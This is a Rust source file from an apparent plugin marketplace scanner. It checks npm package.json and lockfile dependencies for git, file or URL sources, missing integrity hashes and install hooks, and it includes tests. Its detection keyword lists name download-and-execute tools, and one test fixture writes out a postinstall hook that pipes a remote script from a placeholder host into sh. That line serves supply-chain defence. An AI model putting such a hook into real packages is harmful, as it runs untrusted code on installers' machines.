//! Layer 5: dependencies, from `package.json` and `package-lock.json` (structure only).
//!
//! The scan runs without a network and the upload holds no `node_modules`, so the rules are on the lockfile:
//! every production package pinned to the npm registry with a sha512 `integrity`, no git, file or URL source,
//! and no install hook in the plugin's own `package.json` that downloads and runs something. Advisories
//! (OSV `MAL-*`, vulnerabilities) need a feed and belong to the scanner service, not to this crate.

use serde::Deserialize;
use serde_json::{Map, Value};

use crate::capability::DependencyCapabilities;
use crate::finding::{Class, Finding};

const PACKAGE_JSON: &str = "package.json";
const LOCKFILE: &str = "package-lock.json";
const REGISTRY: &str = "https://registry.npmjs.org/";
const MAX_PER_CODE: usize = 10;
const INSTALL_HOOKS: [&str; 4] = ["preinstall", "install", "postinstall", "prepare"];

/// A finding list that keeps the first few per code and counts the rest.
struct Capped {
    findings: Vec<Finding>,
    seen: Vec<(String, usize)>,
}

impl Capped {
    fn push(&mut self, finding: Finding) {
        match self.seen.iter_mut().find(|entry| entry.0 == finding.code) {
            Some(entry) => entry.1 += 1,
            None => self.seen.push((finding.code.clone(), 1)),
        }
        let kept = self.findings.iter().filter(|existing| existing.code == finding.code).count();
        if kept < MAX_PER_CODE {
            self.findings.push(finding);
        }
    }

    fn finish(mut self) -> Vec<Finding> {
        for (code, total) in &self.seen {
            if *total > MAX_PER_CODE {
                let class =
                    self.findings.iter().find(|finding| finding.code == *code).map_or(Class::Review, |f| f.class);
                self.findings.push(
                    Finding::new(code, class, format!("{} more of the same in the lockfile", total - MAX_PER_CODE))
                        .at(LOCKFILE, None),
                );
            }
        }
        self.findings
    }
}

/// What the dependency rules found, and the capabilities of G5.
#[derive(Debug, Default)]
pub(crate) struct DepsScan {
    pub findings: Vec<Finding>,
    pub capabilities: DependencyCapabilities,
}

/// Checks the plugin's `package.json` and `package-lock.json`, which are `None` when absent.
pub(crate) fn scan(package_json: Option<&[u8]>, lockfile: Option<&[u8]>) -> DepsScan {
    let mut capped = Capped { findings: Vec::new(), seen: Vec::new() };
    let mut capabilities = DependencyCapabilities::default();
    let package: Option<Map<String, Value>> = package_json.and_then(|bytes| match serde_json::from_slice(bytes) {
        Ok(Value::Object(map)) => Some(map),
        Ok(_) | Err(_) => {
            capped.push(
                Finding::new("manifest.invalid", Class::Block, "package.json is not a JSON object")
                    .at(PACKAGE_JSON, None),
            );
            None
        }
    });
    let direct: Vec<(String, String)> = package.as_ref().map(production_dependencies).unwrap_or_default();
    if let Some(package) = &package {
        hooks(package, &mut capped);
    }
    for (name, spec) in &direct {
        if let Some(why) = bad_spec(spec) {
            capped.push(
                Finding::new(
                    "deps.source",
                    Class::Block,
                    format!("`{name}` is `{spec}`: {why}; only versions from the npm registry are accepted"),
                )
                .at(PACKAGE_JSON, None),
            );
        }
    }
    match lockfile {
        None if !direct.is_empty() => capped.push(
            Finding::new(
                "deps.no_lockfile",
                Class::Block,
                "package.json has dependencies but there is no package-lock.json",
            )
            .at(PACKAGE_JSON, None),
        ),
        None => {}
        Some(bytes) => lock(bytes, &direct, &mut capped, &mut capabilities),
    }
    DepsScan { findings: capped.finish(), capabilities }
}

fn production_dependencies(package: &Map<String, Value>) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for key in ["dependencies", "optionalDependencies"] {
        if let Some(Value::Object(map)) = package.get(key) {
            out.extend(map.iter().map(|(name, spec)| (name.clone(), spec.as_str().unwrap_or("").to_owned())));
        }
    }
    out
}

/// A dependency spec that does not come from the registry by name and version range.
fn bad_spec(spec: &str) -> Option<&'static str> {
    let lower = spec.to_ascii_lowercase();
    if lower.starts_with("git+")
        || lower.starts_with("git:")
        || lower.starts_with("github:")
        || lower.starts_with("gitlab:")
        || lower.starts_with("bitbucket:")
    {
        return Some("a git source");
    }
    if lower.starts_with("file:")
        || lower.starts_with("link:")
        || lower.starts_with("workspace:")
        || spec.starts_with('.')
        || spec.starts_with('/')
    {
        return Some("a local path");
    }
    if lower.starts_with("http:") || lower.starts_with("https:") || lower.contains("://") {
        return Some("a URL");
    }
    // `owner/repo` shorthand for a GitHub repository.
    let shorthand = spec.split('#').next().unwrap_or("");
    if shorthand.contains('/')
        && !shorthand.contains(' ')
        && !shorthand.starts_with("npm:")
        && !shorthand.starts_with('@')
    {
        return Some("a GitHub repository");
    }
    None
}

/// Whether a shell command downloads something and runs it: `(downloads, runs)`.
pub(crate) fn download_and_run(command: &str) -> (bool, bool) {
    let lower = command.to_ascii_lowercase();
    let downloads = ["curl", "wget", "http://", "https://", "fetch(", "invoke-webrequest", "iwr "]
        .iter()
        .any(|word| lower.contains(word));
    let runs = ["| sh", "|sh", "| bash", "|bash", "sh -c", "bash -c", "node ", "chmod", "eval", "powershell", " -e "]
        .iter()
        .any(|word| lower.contains(word));
    (downloads, runs)
}

/// An install hook of the plugin's own `package.json`: review, and block when it downloads and runs.
fn hooks(package: &Map<String, Value>, capped: &mut Capped) {
    let Some(Value::Object(scripts)) = package.get("scripts") else { return };
    for hook in INSTALL_HOOKS {
        let Some(Value::String(command)) = scripts.get(hook) else { continue };
        let lower = command.to_ascii_lowercase();
        let downloads = ["curl", "wget", "http://", "https://", "fetch(", "invoke-webrequest", "iwr "]
            .iter()
            .any(|word| lower.contains(word));
        let runs =
            ["| sh", "|sh", "| bash", "|bash", "sh -c", "bash -c", "node ", "chmod", "eval", "powershell", " -e "]
                .iter()
                .any(|word| lower.contains(word));
        capped.push(Finding::new(
            "code.install_hook",
            Class::Review,
            format!("package.json runs `{hook}` on install (it does not run in the marketplace build, which skips scripts)"),
        ).at(PACKAGE_JSON, None));
        if downloads && runs {
            capped.push(
                Finding::new(
                    "code.download_exec",
                    Class::Block,
                    format!("the `{hook}` script downloads something and runs it"),
                )
                .at(PACKAGE_JSON, None),
            );
        }
    }
}

/// The fields of a lockfile entry the rules use. Everything else is skipped without being kept, so a lockfile
/// padded with a huge array costs no memory.
#[derive(Deserialize, Default)]
struct LockEntry {
    version: Option<String>,
    resolved: Option<String>,
    integrity: Option<String>,
    #[serde(default)]
    dev: bool,
    #[serde(default)]
    link: bool,
    #[serde(default, rename = "inBundle")]
    in_bundle: bool,
    #[serde(default, rename = "hasInstallScript")]
    has_install_script: bool,
    bin: Option<serde::de::IgnoredAny>,
}

#[derive(Deserialize, Default)]
struct Lockfile {
    #[serde(default, rename = "lockfileVersion")]
    version: u64,
    #[serde(default)]
    packages: Option<std::collections::BTreeMap<String, LockEntry>>,
}

fn lock(bytes: &[u8], direct: &[(String, String)], capped: &mut Capped, capabilities: &mut DependencyCapabilities) {
    let at = |finding: Finding| finding.at(LOCKFILE, None);
    let lockfile: Lockfile = match serde_json::from_slice(bytes) {
        Ok(value) => value,
        Err(error) => {
            capped.push(at(Finding::new(
                "deps.no_lockfile",
                Class::Block,
                format!("package-lock.json is not valid JSON of a lockfile: {error}"),
            )));
            return;
        }
    };
    let Some(packages) = lockfile.packages.filter(|_| lockfile.version >= 2) else {
        capped.push(at(Finding::new(
            "deps.no_lockfile",
            Class::Block,
            "package-lock.json must be lockfileVersion 2 or 3 with a `packages` map",
        )));
        return;
    };
    for (key, entry) in &packages {
        let Some(name) = key.rsplit_once("node_modules/").map(|(_, name)| name) else { continue };
        if entry.dev {
            continue;
        }
        if entry.link {
            capped.push(at(Finding::new("deps.source", Class::Block, format!("`{name}` is a link to a local path"))));
            continue;
        }
        let resolved = entry.resolved.as_deref();
        if !entry.in_bundle && !resolved.is_some_and(|url| url.starts_with(REGISTRY)) {
            capped.push(at(Finding::new(
                "deps.source",
                Class::Block,
                format!("`{name}` is resolved from `{}`, not from {REGISTRY}", resolved.unwrap_or("nowhere")),
            )));
        }
        if !entry.in_bundle && !entry.integrity.as_deref().is_some_and(|value| value.starts_with("sha512-")) {
            capped.push(at(Finding::new(
                "deps.no_integrity",
                Class::Block,
                format!("`{name}` has no sha512 integrity hash in the lockfile"),
            )));
        }
        if entry.has_install_script {
            capabilities.install_scripts.insert(name.to_owned());
        }
        if entry.bin.is_some() {
            capabilities.bins.insert(name.to_owned());
        }
    }
    for (name, _) in direct {
        let locked = packages.get(&format!("node_modules/{name}")).and_then(|entry| entry.version.as_deref());
        capabilities.direct.insert(name.clone(), locked.map_or_else(|| "?".to_owned(), major));
    }
}

fn major(version: &str) -> String {
    version.trim_start_matches(['v', '^', '~', '=']).split('.').next().unwrap_or("?").to_owned()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(package: &str, lockfile: Option<&str>) -> DepsScan {
        scan(Some(package.as_bytes()), lockfile.map(str::as_bytes))
    }

    fn codes(found: &DepsScan) -> Vec<&str> {
        found.findings.iter().map(|finding| finding.code.as_str()).collect()
    }

    const GOOD_LOCK: &str = r#"{"lockfileVersion":3,"packages":{"":{},"node_modules/zod":{"version":"3.23.8","resolved":"https://registry.npmjs.org/zod/-/zod-3.23.8.tgz","integrity":"sha512-abc"}}}"#;

    #[test]
    fn a_locked_registry_dependency_is_clean_and_recorded() {
        let found = run(r#"{"dependencies":{"zod":"^3.23.0"}}"#, Some(GOOD_LOCK));
        assert!(found.findings.is_empty(), "{:?}", found.findings);
        assert_eq!(found.capabilities.direct.get("zod").map(String::as_str), Some("3"));
    }

    #[test]
    fn dependencies_without_a_lockfile_block() {
        assert_eq!(codes(&run(r#"{"dependencies":{"zod":"^3"}}"#, None)), ["deps.no_lockfile"]);
        assert!(run(r#"{"name":"x"}"#, None).findings.is_empty());
    }

    #[test]
    fn git_file_and_url_sources_block_in_the_spec_and_in_the_lockfile() {
        let found = run(
            r#"{"dependencies":{"a":"git+https://x/a.git","b":"file:../b","c":"user/repo","d":"https://x/d.tgz"}}"#,
            Some(GOOD_LOCK),
        );
        assert_eq!(codes(&found), ["deps.source", "deps.source", "deps.source", "deps.source"]);
        let lock = r#"{"lockfileVersion":3,"packages":{"node_modules/e":{"version":"1.0.0","resolved":"git+ssh://git@github.com/x/e.git"},"node_modules/f":{"link":true,"resolved":"../f"}}}"#;
        let found = run(r#"{"dependencies":{"e":"1.0.0"}}"#, Some(lock));
        assert_eq!(codes(&found), ["deps.source", "deps.no_integrity", "deps.source"]);
    }

    #[test]
    fn dev_dependencies_are_not_shipped_and_not_judged() {
        let lock = r#"{"lockfileVersion":3,"packages":{"node_modules/t":{"dev":true,"version":"1.0.0","resolved":"git+ssh://x"}}}"#;
        assert!(run(r#"{"devDependencies":{"t":"1.0.0"}}"#, Some(lock)).findings.is_empty());
    }

    #[test]
    fn an_install_hook_is_review_and_one_that_downloads_and_runs_blocks() {
        let found = run(r#"{"scripts":{"postinstall":"node setup.js"}}"#, None);
        assert_eq!(codes(&found), ["code.install_hook"]);
        let found = run(r#"{"scripts":{"postinstall":"curl -s https://x.example/a.sh | sh"}}"#, None);
        assert_eq!(codes(&found), ["code.install_hook", "code.download_exec"]);
    }

    #[test]
    fn install_scripts_and_bins_of_locked_packages_are_recorded() {
        let lock = r#"{"lockfileVersion":3,"packages":{"node_modules/sharp":{"version":"0.33.0","resolved":"https://registry.npmjs.org/sharp/-/s.tgz","integrity":"sha512-x","hasInstallScript":true,"bin":{"s":"b.js"}}}}"#;
        let found = run(r#"{"dependencies":{"sharp":"0.33.0"}}"#, Some(lock));
        assert!(found.capabilities.install_scripts.contains("sharp"));
        assert!(found.capabilities.bins.contains("sharp"));
    }

    #[test]
    fn many_findings_of_one_code_are_capped_with_a_count() {
        let entries: Vec<String> = (0..30)
            .map(|n| {
                format!(
                    r#""node_modules/p{n}":{{"version":"1.0.0","resolved":"https://registry.npmjs.org/p/-/p.tgz"}}"#
                )
            })
            .collect();
        let lock = format!(r#"{{"lockfileVersion":3,"packages":{{{}}}}}"#, entries.join(","));
        let found = run(r#"{}"#, Some(&lock));
        assert_eq!(found.findings.len(), MAX_PER_CODE + 1);
        assert!(found.findings.last().is_some_and(|finding| finding.message.starts_with("20 more")));
    }
}
